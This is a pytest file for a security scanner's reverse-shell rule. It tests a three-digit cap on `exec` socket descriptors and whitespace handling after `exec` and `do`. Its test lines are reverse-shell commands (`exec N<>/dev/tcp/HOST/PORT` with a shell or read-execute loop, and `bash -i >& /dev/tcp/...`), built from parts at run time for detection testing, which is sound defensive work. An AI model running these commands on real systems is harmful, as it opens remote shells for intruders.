"""The `exec` descriptor of a socket device has at most three digits (fix round of step 15).

Form 2 of `REVERSE_SHELL` reads `exec N<>/dev/tcp/H/P` followed by a shell or a loop on a
descriptor. The independent verifier changed the cap of the descriptor from `{1,3}` to `{1,4}` and
no row failed, although form 0 pins its own cap (`1966>&` is not read, in
`test_rules_reverse_shell_boundaries.py`): the digit cap of the `exec` descriptor was pinned by no
row. The line that tells the two apart is `exec 1966<>` followed by a shell on the same descriptor.

The cap is the same for both forms and for the same reason: a descriptor of four digits is not one
that a script of a skill uses (a process starts with three and a shell hands out the ones above
nine), so the line is read as the prose that it is. A descriptor of one to three digits is read.

A second sweep of the same round, over the form 2, left two more edges open: `exec` and `do` are
words that need a blank (or a tab) after them, so `exec5<>/dev/tcp/H/P` (the word `exec5`) and
`do$l >&5` (the word `do$l`) are no commands of a shell and no hit.

No file of this test holds a whole attack line: each one is joined from parts at run time.
"""

from pathlib import Path
from typing import Final

import pytest

from tests.security.reverse_shell_helpers import RULE_ID, readers, scan_script
from tests.security.test_rules_reverse_shell import (
    BASH,
    HOST,
    PORT,
    SH,
    SURFACES,
    TCP,
    UDP,
    net_003,
    view_of,
)
from yakiire.security.models import Severity, Surface

FORM_EXEC: Final = 2
MAX_DIGITS: Final = 3


def _opened(digits: str, device: str = TCP) -> str:
    return f"exec {digits}<>{device}{HOST}/{PORT}"


def _shell_on(digits: str) -> str:
    return f"{SH} <&{digits}"


def _loop_on(digits: str) -> str:
    return f"while read l <&{digits}; do $l >&{digits}; done"


# a descriptor of one to three digits, with a shell and with a loop on it
READ: Final[tuple[str, ...]] = tuple(
    f"{_opened(digits, device)}; {follow(digits)}"
    for digits in ("5", "55", "196", "100", "255")
    for device in (TCP, UDP)
    for follow in (_shell_on, _loop_on)
)

# the same lines with a descriptor of four digits or more: no hit
NOT_READ: Final[tuple[str, ...]] = tuple(
    f"{_opened(digits, device)}; {follow(digits)}"
    for digits in ("1966", "1000", "0196", "19666", "123456")
    for device in (TCP, UDP)
    for follow in (_shell_on, _loop_on)
)


# the two words of form 2 that need a blank after them (a second sweep of this round left them
# open): `exec5<>` is the word `exec5` and `do$l` the word `do$l`, which are no commands of a shell
GLUED_WORDS: Final[tuple[str, ...]] = (
    f"exec5<>{TCP}{HOST}/{PORT}; {_shell_on('5')}",
    f"exec55<>{UDP}{HOST}/{PORT}; {_shell_on('55')}",
    f"exec5<>{TCP}{HOST}/{PORT}; {_loop_on('5')}",
    f"{_opened('5')}; while read l <&5; do$l >&5; done",
    f"{_opened('5')}; while read l <&5; do${{l}} >&5; done",
    f"{_opened('5', UDP)}; while read l <&5; do$l >&5; done",
)

# the same two words with a tab for the blank: still the commands
TABBED_WORDS: Final[tuple[str, ...]] = (
    f"exec\t5<>{TCP}{HOST}/{PORT}; {_shell_on('5')}",
    f"{_opened('5')}; while read l <&5; do\t$l >&5; done",
)


def _severity(surface: Surface) -> Severity:
    return Severity.CRITICAL if surface == "code" else Severity.MEDIUM


@pytest.mark.parametrize("line", READ, ids=[text[:60] for text in READ])
def test_a_descriptor_of_up_to_three_digits_is_read_by_the_exec_form_and_no_other(
    line: str,
) -> None:
    assert readers(line) == [FORM_EXEC]


@pytest.mark.parametrize("line", NOT_READ, ids=[text[:60] for text in NOT_READ])
def test_a_descriptor_of_four_digits_or_more_is_no_hit(line: str) -> None:
    assert readers(line) == []


@pytest.mark.parametrize("line", GLUED_WORDS, ids=[text[:60] for text in GLUED_WORDS])
def test_exec_and_do_are_words_of_their_own_and_a_glued_word_is_no_hit(line: str) -> None:
    assert readers(line) == []


@pytest.mark.parametrize("line", TABBED_WORDS, ids=[text[:60] for text in TABBED_WORDS])
def test_a_tab_is_a_blank_after_exec_and_after_do(line: str) -> None:
    assert readers(line) == [FORM_EXEC]


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize("line", [*NOT_READ, *GLUED_WORDS], ids=lambda text: text[:60])
def test_no_surface_reads_the_exec_lines_that_the_form_leaves_alone(
    line: str, surface: Surface
) -> None:
    assert net_003(view_of(line, surface)) == ()


@pytest.mark.parametrize("surface", SURFACES)
def test_the_widest_descriptor_is_one_finding_at_the_exec_in_every_surface(
    surface: Surface,
) -> None:
    line = f"{_opened('1' * MAX_DIGITS)}; {_shell_on('1' * MAX_DIGITS)}"
    (found,) = net_003(view_of(line, surface))
    assert (found.rule_id, found.severity) == (RULE_ID, _severity(surface))
    assert (found.line, found.col) == (1, 1)


def test_the_cap_is_three_digits() -> None:
    inside = f"{_opened('1' * MAX_DIGITS)}; {_shell_on('1')}"
    outside = f"{_opened('1' * (MAX_DIGITS + 1))}; {_shell_on('1')}"
    assert readers(inside) == [FORM_EXEC]
    assert readers(outside) == []


def test_a_script_that_opens_a_descriptor_of_four_digits_is_no_reverse_shell(
    tmp_path: Path,
) -> None:
    line = f"{_opened('1966')}; {_shell_on('1966')}"
    _, _, rule_ids = scan_script(tmp_path, line)
    assert RULE_ID not in rule_ids


def test_a_script_that_opens_a_descriptor_of_three_digits_is_do_not_install(
    tmp_path: Path,
) -> None:
    line = f"{_opened('196')}; {_shell_on('196')}"
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (1, "DO_NOT_INSTALL")
    assert RULE_ID in rule_ids


def test_the_cap_of_the_exec_descriptor_does_not_hide_a_shell_that_form_0_reads() -> None:
    """The cap is of the descriptor that `exec` opens; a shell on a socket device is still read."""
    line = f"{_opened('1966')}; {BASH} -i >& {TCP}{HOST}/{PORT} 0>&1"
    assert readers(line) == [0]
